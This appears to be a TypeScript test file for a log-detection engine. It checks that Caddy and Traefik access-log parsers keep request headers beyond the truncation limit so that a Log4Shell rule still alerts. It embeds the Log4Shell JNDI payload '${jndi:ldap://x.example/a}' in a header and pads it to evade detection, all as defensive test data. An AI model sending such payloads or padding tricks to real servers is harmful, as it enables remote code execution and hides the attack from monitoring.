/**
 * Caddy writes every header of a request, and an event keeps the first 8,192 characters of its
 * line. What a rule looks for anywhere in the line was looked for there and in the fields (S70),
 * and of the headers only two are fields. So a header after the first 8,192 characters was looked
 * at by no rule, and nothing said so: no field was cut.
 *
 * The lines are the ones that Caddy 2.6.2 wrote for the same request, with Log4Shell in a header
 * of its own, asked for as usual and behind 8,200 letters in three places. It answered 200 to
 * each (unseen review, R07).
 */
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { MAX_MESSAGE_LENGTH, type NormalizedEvent, type WebLogSource } from '@centinela/shared';
import { describe, expect, it } from 'vitest';
import { createEngine } from '../../../src/detection/engine.js';
import { MAX_FIELD_LENGTH } from '../../../src/parsers/common.js';
import { createParserRegistry } from '../../../src/parsers/index.js';
import { repoRoot } from '../../../src/paths.js';
import type { IngestContext } from '../../../src/pipeline/types.js';
import { ruleSetFrom, testId } from '../../detection/helpers.js';

type Event = Omit<NormalizedEvent, 'id' | 'ingestedAt'>;
const registry = createParserRegistry();
const ctx: IngestContext = {
  source: 'caddy_access',
  host: 'web-01',
  receivedAt: new Date('2026-12-28T01:10:00Z'),
  timezone: 'UTC',
};

function read(source: WebLogSource, line: string): Event {
  const result = registry.get(source)?.parse(line, { ...ctx, source });
  if (result?.ok !== true) throw new Error(`${result?.reason}: ${line.slice(0, 200)}`);
  return result.event;
}

const rule = (path: string) => readFileSync(join(repoRoot, 'rules', path), 'utf8');
const LOG4J = 'sigma/emerging-threats/2021/Exploits/CVE-2021-44228/web_cve_2021_44228_log4j.yml';
const CUT = 'centinela/web/web_request_cut.yml';
const rules = ruleSetFrom({ [LOG4J]: rule(LOG4J), [CUT]: rule(CUT) });
const raised = (event: Event): string[] =>
  createEngine(rules)
    .process({ ...event, id: testId(), ingestedAt: event.ts })
    .map(({ rule: { title } }) => title);

const JNDI = '${jndi:ldap://x.example/a}';
const LONG = 'a'.repeat(8_200);
/** A line of Caddy 2.6.2: the address, and the headers in the order in which it wrote them. */
const caddy = (uri: string, headers: Array<[string, string]>) =>
  `{"level":"info","ts":1798419989.30671,"logger":"http.log.access.log0","msg":"handled request","request":{"remote_ip":"127.0.0.1","remote_port":"35584","proto":"HTTP/1.1","method":"GET","host":"tienda.example","uri":"${uri}","headers":{${headers
    .map(([name, value]) => `"${name}":["${value}"]`)
    .join(
      ',',
    )}}},"user_id":"","duration":0.041146447,"size":5,"status":200,"resp_headers":{"Date":["Mon, 28 Dec 2026 01:06:29 GMT"],"Content-Type":["text/plain"],"Content-Length":["5"],"Server":["Caddy","BaseHTTP/0.6 Python/3.13.18"]}}`;
const WRITTEN: Array<[string, string]> = [
  [
    'behind a long address',
    caddy(`/${LONG}`, [
      ['X-Api-Version', JNDI],
      ['Connection', 'close'],
    ]),
  ],
  [
    'behind a long user agent',
    caddy('/tienda', [
      ['Connection', 'close'],
      ['User-Agent', LONG],
      ['X-Api-Version', JNDI],
    ]),
  ],
  [
    'behind another header',
    caddy('/tienda', [
      ['X-Relleno', LONG],
      ['X-Api-Version', JNDI],
      ['Connection', 'close'],
    ]),
  ],
];
const USUAL = caddy('/tienda', [
  ['X-Api-Version', JNDI],
  ['Connection', 'close'],
]);

describe('a header of Caddy after what an event keeps of its line', () => {
  it('raises its alert as usual, and its line is whole in the event', () => {
    const event = read('caddy_access', USUAL);
    expect(event.message).toBe(USUAL);
    expect(raised(event)).toEqual(['Log4j RCE CVE-2021-44228 Generic']);
    // The line says them already.
    expect(event.fields).not.toHaveProperty(['http.request.headers']);
  });

  it.each(WRITTEN)('is looked at: %s', (_name, line) => {
    expect(line.indexOf(JNDI)).toBeGreaterThan(MAX_MESSAGE_LENGTH);
    const event = read('caddy_access', line);
    expect(event.message).toHaveLength(MAX_MESSAGE_LENGTH);
    expect(event.message).not.toContain(JNDI);
    expect(raised(event)).toEqual(['Log4j RCE CVE-2021-44228 Generic']);
    // Nothing of it was cut, so it does not say that something was.
    expect(event.fields).not.toHaveProperty(['log.flags']);
  });

  it('has them as the client sent them, one in each line', () => {
    const event = read(
      'caddy_access',
      caddy(`/${LONG}`, [
        ['X-Api-Version', JNDI],
        ['Accept', 'text/html\\",\\"x'],
        ['X-Dos', 'uno","dos'],
      ]),
    );
    expect(event.fields['http.request.headers']).toBe(
      `X-Api-Version: ${JNDI}\nAccept: text/html","x\nX-Dos: uno\nX-Dos: dos`,
    );
  });

  it('says that something was left out when they are more than a field keeps', () => {
    const event = read(
      'caddy_access',
      caddy('/tienda', [
        ['X-Relleno', 'a'.repeat(MAX_FIELD_LENGTH)],
        ['X-Api-Version', JNDI],
      ]),
    );
    expect(event.fields['log.flags']).toBe('truncated');
    expect(String(event.fields['http.request.headers'])).toHaveLength(MAX_FIELD_LENGTH);
    // Whoever hides like that is seen for hiding (S70-04).
    expect(raised(event)).toEqual(['Web request too long to be read whole']);
  });

  it('costs what the line is long, also with a header for each character', () => {
    const many = Array.from({ length: 60_000 }, (_, i): [string, string] => [`X-${i}`, 'a']);
    const event = read('caddy_access', caddy('/tienda', many));
    expect(String(event.fields['http.request.headers'])).toHaveLength(MAX_FIELD_LENGTH);
    expect(event.fields['log.flags']).toBe('truncated');
  });
});

describe('a header of Traefik after what an event keeps of its line', () => {
  // Traefik writes the headers that it is told to keep, each under `request_` and its name, after
  // the address. The configuration of the panel keeps two, which are fields. With all of them:
  const traefik = (path: string, headers: Record<string, string>) =>
    JSON.stringify({
      ClientAddr: '127.0.0.1:52508',
      ClientHost: '127.0.0.1',
      ClientUsername: '-',
      DownstreamContentSize: 5,
      DownstreamStatus: 200,
      Duration: 2312786,
      RequestAddr: 'tienda.example',
      RequestHost: 'tienda.example',
      RequestMethod: 'GET',
      RequestPath: path,
      RequestProtocol: 'HTTP/1.1',
      RouterName: 'tienda@file',
      StartUTC: '2026-12-27T09:44:22.123456789Z',
      level: 'info',
      msg: '',
      ...Object.fromEntries(
        Object.entries(headers).map(([name, value]) => [`request_${name}`, value]),
      ),
      time: '2026-12-27T04:44:22-05:00',
    });

  it('is looked at behind a long address', () => {
    const line = traefik(`/${LONG}`, { 'User-Agent': 'curl/8.5.0', 'X-Api-Version': JNDI });
    expect(line.indexOf(JNDI)).toBeGreaterThan(MAX_MESSAGE_LENGTH);
    const event = read('traefik_access', line);
    expect(raised(event)).toEqual(['Log4j RCE CVE-2021-44228 Generic']);
    expect(event.fields['http.request.headers']).toBe(
      `User-Agent: curl/8.5.0\nX-Api-Version: ${JNDI}`,
    );
    expect(event.fields).not.toHaveProperty(['log.flags']);
  });

  it('has no field for them when the line says them', () => {
    const event = read('traefik_access', traefik('/tienda', { 'X-Api-Version': JNDI }));
    expect(raised(event)).toEqual(['Log4j RCE CVE-2021-44228 Generic']);
    expect(event.fields).not.toHaveProperty(['http.request.headers']);
  });
});
